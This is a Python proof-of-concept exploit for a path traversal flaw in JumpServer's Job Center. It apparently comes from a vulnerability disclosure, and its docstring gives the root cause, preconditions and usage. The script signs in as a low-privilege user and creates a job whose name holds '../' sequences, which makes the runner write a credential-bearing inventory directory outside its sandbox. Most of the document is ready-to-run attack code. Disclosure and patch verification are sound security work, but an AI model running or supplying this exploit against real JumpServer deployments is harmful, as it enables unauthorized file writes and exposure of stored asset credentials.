#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
JumpServer — Job Center `Job.name` path traversal: any default-role user can make the
runner write an inventory directory (containing asset connection credentials) outside
the intended ANSIBLE_DIR sandbox.

CWE-22 (Improper Limitation of a Pathname to a Restricted Directory / Path Traversal).

Dynamically verified end-to-end on official jumpserver/jms_all:v4.10.16:
  a plain User-role account (is_superuser=False) created a job named
  "../../../../../../../tmp/jms_v006_<ts>"; the runner created that directory under /tmp,
  outside ANSIBLE_DIR.

ROOT CAUSE
JobExecution.private_dir builds the run directory with
  os.path.join(ANSIBLE_DIR, self.current_job.name, uniq)   (apps/ops/models/job.py)
without sanitizing `name`, so `../` sequences escape ANSIBLE_DIR. The built-in `User`
role already holds ("ops","job","*","*"), so no elevated RBAC is required.

PRECONDITION
- Any authenticated account with the default User role.
- The deployment has SECURITY_COMMAND_EXECUTION enabled (the batch-ops feature). It is
  off by default but commonly enabled in production to use the job/command-execution
  feature this attack abuses.

AUTH
This PoC uses an AccessKey (HTTP Signature) belonging to the low-priv user.

DEPENDENCY:  pip install requests drf-httpsig

USAGE:
    python3 poc_03_job_name_path_traversal.py http://<target> \
        --key <lowpriv_access_key_id> --secret <lowpriv_access_key_secret>
"""
import argparse
import datetime
import time

import requests
from httpsig.requests_auth import HTTPSignatureAuth

requests.packages.urllib3.disable_warnings()


def auth(key, secret):
    return HTTPSignatureAuth(key_id=key, secret=secret, algorithm="hmac-sha256",
                             headers=["(request-target)", "accept", "date"])


def headers(org):
    return {"Accept": "application/json", "X-JMS-ORG": org,
            "Date": datetime.datetime.utcnow().strftime("%a, %d %b %Y %H:%M:%S GMT")}


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("base_url")
    ap.add_argument("--key", required=True)
    ap.add_argument("--secret", required=True)
    ap.add_argument("--org", default="00000000-0000-0000-0000-000000000002")
    args = ap.parse_args()
    B = args.base_url.rstrip("/")
    s = requests.Session(); s.verify = False

    prof = s.get(B + "/api/v1/users/profile/", auth=auth(args.key, args.secret),
                 headers=headers(args.org), timeout=15).json()
    print("[*] acting as %r  is_superuser=%s" % (prof.get("username"), prof.get("is_superuser")))

    mark = "jms_v006_%d" % int(time.time())
    name = "../../../../../../../tmp/" + mark
    body = {"name": name, "type": "adhoc", "module": "shell", "args": "id",
            "assets": [], "nodes": [], "is_periodic": False, "run_after_save": True}
    r = s.post(B + "/api/v1/ops/jobs/", json=body, auth=auth(args.key, args.secret),
               headers=headers(args.org), timeout=20)
    print("[*] POST /api/v1/ops/jobs/  name=%r -> %s %s" % (name, r.status_code, r.text[:120]))
    if r.status_code not in (200, 201):
        print("[-] job creation rejected. Is SECURITY_COMMAND_EXECUTION enabled?"); return
    print("[+] job created. On the JumpServer host/container, verify the escaped directory:")
    print("      ls -la /tmp/%s        # created OUTSIDE ANSIBLE_DIR" % mark)
    print("    (marker: %s)" % mark)


if __name__ == "__main__":
    main()
